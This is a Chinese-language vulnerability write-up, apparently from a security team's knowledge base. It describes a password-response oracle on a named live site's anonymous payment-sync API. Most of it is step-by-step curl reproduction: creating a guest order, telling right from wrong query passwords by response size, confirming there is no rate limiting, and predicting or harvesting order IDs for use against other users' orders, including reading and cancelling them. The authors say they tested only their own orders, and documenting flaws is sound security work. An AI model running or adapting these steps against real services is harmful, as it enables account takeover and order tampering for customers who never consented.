# hazewang.cn / Haze Card AI：POST /api/v1/public/payments/dulupay/sync 的订单查询密码响应差分 oracle

## 一句话结论
该支付同步端点在零 Cookie / 零 Authorization / 零 Token 下即可访问，唯一门禁是 JSON body 里的 `orderId` + `queryPassword`。响应按「密码是否正确」落入**三种长度不同的固定文案**，逐字节稳定：

| 形态 | 状态码 | 体量 | body |
|---|---|---|---|
| 缺 `queryPassword` / 错 `queryPassword` | 400 | 46B | `{"detail":"订单号或查询密码不正确"}` |
| `queryPassword` 正确（过了密码门） | 400 | 31B | `{"detail":"订单号不存在"}` |
| `orderId` 在基础表里不存在 | 400 | 28B | `{"detail":"订单不存在"}` |

31B 与 46B 的差异就是「密码对 / 错」的二值信号，且 28B 可把「单号问题」与「口令问题」区分开，避免误判。全程无 429、无 `Retry-After`、无递增延迟、无锁定。

> 正确密码返回的是「订单号不存在」而不是订单数据——这是**该实例的附带实现缺陷**：密码门之后的 sync 读路径与写路径看的不是同一份订单集合（1 秒前由本站 200 建出、有效期未过的 pending 单在此读不到）。对 oracle 而言这反而是最好的信号：密码一过，响应形态立刻改变。
> 换到别的实现时，密码正确的分支可能是 `200 + 订单对象`、也可能是别的文案；**判据应抽象成「该分支与错密码分支稳定不同形」，而不是背 31B 这个数字。**

## 前置条件
- 无需任何账号 / Cookie / Authorization；端点对公网匿名开放。
- 需要一个**真实存在的 orderId**：
  - 首选 `POST /api/v1/public/orders` 匿名建单自己拿（`checkoutMode:"guest"`，200 返回 `id`）；
  - 或从交易场景 / `paymentRemark` 泄露（本族 `paymentRemark` 形如 `<订单号后6位>-<wechatId>`，订单号同时可被时间推演，见下）。
- `queryPassword` 服务端仅要求 `min_length=4`，无复杂度、无 `max_length`。
- 通道：必须 `curl -k --noproxy '*' --http1.1` 直连 `www.<domain>:443`。该域经平台 mitm 代理会 TLS 握手中断，走代理必得假阴性。
- 授权边界：只打自建单，不枚举、不遍历他人单号；口令类验证按 ≤50 次/入口、≤5 分钟执行。

## 复现步骤

### 0) 建对照靶单
```bash
H='https://www.hazewang.cn'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k --noproxy '*' --http1.1 -H 'Content-Type: application/json' -H "Origin: $H" -H "User-Agent: $UA")

curl "${C[@]}" -D - -X POST "$H/api/v1/public/orders" \
  -d '{"productId":"pay-smoke-001","quantity":1,"wechatId":"wxtest_<rand>","queryPassword":"<TEST_PW>","checkoutMode":"guest"}'
```
期望 `200`（样本 1216B），返回 `id`（形如 `HZ2026` + 12 位数字 + 6 位 hex）、`paymentStatus=pending`、`orderStatus=pending_payment`、`canContinuePayment=true`、`paymentExpiryStatus=active`。
**不付款、不取消**，保持未关闭——排除「单已取消才报错」的混淆项。

### 1) 阴性基线：只传 orderId
```bash
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' -X POST \
  "$H/api/v1/public/payments/dulupay/sync" -d '{"orderId":"<ORDER_ID>"}'
```
期望 `400 / 46B / {"detail":"订单号或查询密码不正确"}`。说明 orderId 不是唯一凭据。

### 2) 错密码（应与上一步逐字节同 sha256）
```bash
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' -X POST \
  "$H/api/v1/public/payments/dulupay/sync" \
  -d '{"orderId":"<ORDER_ID>","queryPassword":"WrongGuess1X"}'
```

### 3) 主判据：建单时的正确密码
```bash
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' -X POST \
  "$H/api/v1/public/payments/dulupay/sync" \
  -d '{"orderId":"<ORDER_ID>","queryPassword":"<TEST_PW>"}'
```
本实例期望 `400 / 31B / {"detail":"订单号不存在"}`。**与步骤 1/2 不同形即判定密码比对通过。**

### 4) 第三态：不存在的单号
```bash
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' -X POST \
  "$H/api/v1/public/payments/dulupay/sync" \
  -d '{"orderId":"HZ202601010000000000","queryPassword":"x"}'
```
期望 `400 / 28B / {"detail":"订单不存在"}`。用于把「单号不在库」与「密码错」分开。

### 5) 稳定性 / 限速确认
```bash
for i in 1 2 3 4 5; do
  curl "${C[@]}" -o /dev/null -w "http=%{http_code} size=%{size_download} t=%{time_total}\n" \
    -X POST "$H/api/v1/public/payments/dulupay/sync" \
    -d "{\"orderId\":\"<ORDER_ID>\",\"queryPassword\":\"WrongGuess$i\"}"
done
```
期望：全部 `http=400`、`size=46`，耗时平稳，无 429、无 `Retry-After`、无递增延迟。
再重放一次步骤 3，确认 31B 分支 sha256 不变（排除抖动）。

### 6) 阴性对照：orderId 能否单独发起支付
```bash
curl "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' -X POST \
  "$H/api/v1/public/payments/alipay/create" -d '{"orderId":"<ORDER_ID>"}'
```
本实例 `400 / 46B`（与错密码同 sha），零支付链接、零金额、零订单字段 ⇒ `alipay/create` 面不构成独立入口。
不同实现可能放开，需单测——若返回支付链接，那是更高危的另一条结论。

## 判据速查
| 观测 | 结论 |
|---|---|
| 缺/错密码 → 400 / 46B 固定文案 | 负端成立 |
| 正确密码 → 与 46B 不同形（本例 31B）且可复现同 sha | 正端成立，密码门可被二值读出 |
| 不存在单号 → 第三态（本例 28B） | 可区分「单号问题」与「口令问题」 |
| 连打错密码无 429 / 无递增延迟 / 无锁定 | 无限速在线口令验证面成立 |
| 空串 → 422 `min_length=4`；超长串通过校验层 | 口令策略极弱，猜解空间小 |
| 正确密码也返回 46B | 密码比对未过：核对单号是否一致、单是否已取消/过期、是否带前后空格（本族服务端有 trim 习惯） |
| 正确密码返回 200 + 完整订单 | 更好，直接读单；oracle 结论不变 |

## 影响与后续利用
- **读**：命中口令后可进入查单分支（本实例该分支查不到单，属实现缺陷；同族多数实现会直接回吐订单对象：金额、商品、`paymentRemark`、支付/订单状态、库内 `queryPassword` 明文）。
- **写**：本族同一 `queryPassword` 同时是 `PATCH /api/v1/public/orders/{id}/cancel` 与 `POST /api/v1/public/orders/{id}/session` 的门禁（同站已由 kb#27690 在**自建单**上验证 cancel 可用）；对他人订单的写操作未在本轮执行。
- **可枚举性**：订单号 `HZ+yyyyMMddHHmmss+6位hex` 熵极低、可由下单秒推演（见 kb#cardora-order-no-zero-entropy-time-shift23-predictable 的同类推演方法），`paymentRemark` 还会直接泄露订单号后 6 位与 `wechatId` ⇒ 「已知 orderId」这一前置在真实交易场景中很廉价。
- 与同站另一条 oracle 的关系（**不同入口，别混用**）：
  - kb#27690 `hazewang-orders-409-querypassword-oracle-unlimited`：打 `POST /api/v1/public/orders` 的**建单撞单分支**，以 `wechatId` 为键，错→400/48B、对→409/约1134B（回吐完整订单 + 库内口令明文）。
  - kb#hazewang-order-query-querypassword-plaintext-echo：`POST /api/v1/public/orders/query` **查询成功时**明文回显 `queryPassword`。
  - 本条：打 **payments/dulupay/sync 支付同步读路径**，以 `orderId` 为键，三态长度差分。三条并存说明该站订单凭据校验面整体缺速率限制与统一错误口径。

## 常见失败原因
1. **走平台 / 本机 mitm 代理**：TLS 握手中断或响应被改写 → 全阴性假结论。必须 `--noproxy '*'`。
2. **用不存在的 orderId 试密码**：只会拿到 28B 第三态，永远看不到密码正确分支。先建单拿真单号。
3. **单已取消 / 已过期**：sync 分支行为可能改变，重新建一张 pending 单。
4. **把 46B 当成"接口不通"**：46B 固定文案正是负端判据，接口是通的。
5. **只看 HTTP 状态码**：本族三态**状态码全是 400**，必须同时比对 `Content-Length` / body 文案 / sha256。
6. **误以为 31B 是"单号错误"**：31B 只在密码比对通过后出现；单号不存在是 28B。先跑步骤 4 建立第三态基线再判。
7. **用 GET 或表单编码**：接口是 `POST` + `Content-Type: application/json`，方法/编码不对会落到别的分支。

## 证伪条件
1. 换一张全新 pending 单 + 其正确密码打 sync，仍返回 46B 而非「与错密码不同形」的分支 ⇒ 密码差分不成立（个例）。
2. 「正确」分支对错误密码也出现 ⇒ 该分支不承载密码正确性信息。
3. 同一单号连续错密码出现 429 或递增延迟 ⇒ 无限速结论不成立。
4. 若 `GET /api/v1/public/orders/query` 用同一 orderId + 正确密码能正常读到该单 ⇒「查单域不一致」降级为单路由 bug，但密码 oracle 仍成立。

## 验证边界
- 仅自建 guest 单，未付款、未访问第三方支付域（qr.alipay.com / api.dulupay.com 等）、未点击支付链接、未枚举他人单号。
- 未取得后台会话 / 服务器权限 / 数据库权限；本条为业务逻辑层口令验证面。